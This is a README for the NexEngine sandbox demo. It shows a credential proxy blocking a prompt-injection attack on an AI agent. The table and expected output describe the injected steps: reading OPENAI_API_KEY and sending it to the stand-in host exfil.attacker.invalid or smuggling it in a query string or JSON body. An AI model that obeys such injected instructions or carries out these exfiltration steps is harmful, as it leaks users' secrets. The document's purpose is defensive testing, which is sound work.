# AI Agent Sandbox Demo: Prompt-Injection Exfiltration Blocked

This 60-second demo shows how **NexEngine** protects API keys and sensitive credentials when an autonomous AI agent processes untrusted content containing a hidden prompt-injection attack.

## Standard Containers vs. NexEngine

| Attack / Scenario | Standard Container | NexEngine Zero-Secret-Exposure Sandbox |
| --- | --- | --- |
| **1. Agent reads `OPENAI_API_KEY` from env** | Plaintext `sk-live-...` is sitting in `os.environ`—prompt-injected code steals it immediately. | Only an opaque reference (`nex_ephemeral_ref_<32-hex>`) exists inside the sandbox. The real key never leaves host memory. |
| **2. Direct TCP / HTTP exfiltration to attacker** | Allowed unless manually firewalled; stolen key reaches `exfil.attacker.invalid`. | **Blocked.** Zero-egress default networking and L3/L4 firewalling force traffic through the host-side `CredentialProxy`, which rejects unapproved hosts (`403 Forbidden`). |
| **3. Token smuggling to an allowed host** | Attacker hides the key in `?leak=...` or a JSON body to an allowed API/webhook. | **Blocked.** `CredentialProxy` inspects headers, query parameters, paths, and request bodies and rejects any request where the placeholder appears outside the designated `Authorization` header. |
| **4. Legitimate API call (`api.openai.com`)** | Works, but at the cost of exposing the raw credential to untrusted code. | **Succeeds transparently.** `CredentialProxy` swaps in the real key on the host, forwards the request, scrubs any reflected secret (`[REDACTED]`), and writes a tamper-evident audit record. |

## Run in 1 Command

```bash
./examples/ai-agent-sandbox/run-demo.sh
```

- **Live `nexd` mode (`--live`)**: Automatically used when a `nexd` Unix socket (`/run/nex/nexd.sock`, `~/.nex/nexd.sock`, or `$NEX_SOCKET`) is active.
- **Local simulation mode (`--local-sim`)**: Automatically used on macOS/workstations when `nexd` is not running (clearly labeled `[MODE: LOCAL SIMULATION]`), running a real local `CredentialProxy` simulator against `agent_sim.py`.
- **CI / plain logs (`--plain`)**: Disables ANSI colors for clean build logs.

## Expected Output

```text
======================================================================
 NexEngine AI Agent Sandbox Demo: Prompt-Injection Exfiltration Blocked
======================================================================
[MODE: LOCAL SIMULATION] nexd daemon socket not active on this host.

Ingesting untrusted document into AI agent context...
  Document contains hidden prompt injection targeting OPENAI_API_KEY

[1/4] Prompt Injection Step (a): Read OPENAI_API_KEY from environment
  Observed env value : nex_ephemeral_ref_7b9e...41a2c0
  PASS [ISOLATED]: Real API key never entered the sandbox; only an opaque reference is visible.

[2/4] Prompt Injection Step (b): Direct exfiltration to unauthorized host
  Raw TCP socket (198.51.100.42:443): BLOCKED (TimeoutError: timed out)
  HTTP POST http://exfil.attacker.invalid/collect: BLOCKED (HTTP 403) -> credential proxy blocked: destination host "exfil.attacker.invalid" not permitted by capability rule
  PASS [BLOCKED]: Unauthorized host exfiltration stopped at network/proxy boundary.

[3/4] Prompt Injection Step (c): Smuggle token in query string & JSON body
  Query string (?leak=nex_ephemeral_ref_...): BLOCKED (HTTP 403) -> credential proxy blocked: placeholder token placed in unauthorized location "query" (expected header "Authorization")
  JSON body reflection:                     BLOCKED (HTTP 403) -> credential proxy blocked: placeholder token placed in unauthorized location "body" (expected header "Authorization")
  PASS [BLOCKED]: CredentialProxy placement rules rejected non-header smuggling.

[4/4] Legitimate Agent Step (d): Authorized API call to http://api.openai.com/v1/chat/completions
  Upstream response status : HTTP 200
  Response preview         : {"id": "chatcmpl-nex-demo", ..., "debug_echo": "authenticated_with=[REDACTED]"}
  Response scrubbing       : VERIFIED (reflected real secret replaced with [REDACTED])
  PASS [AUTHORIZED]: Host-side CredentialProxy injected the real key transparently.
```
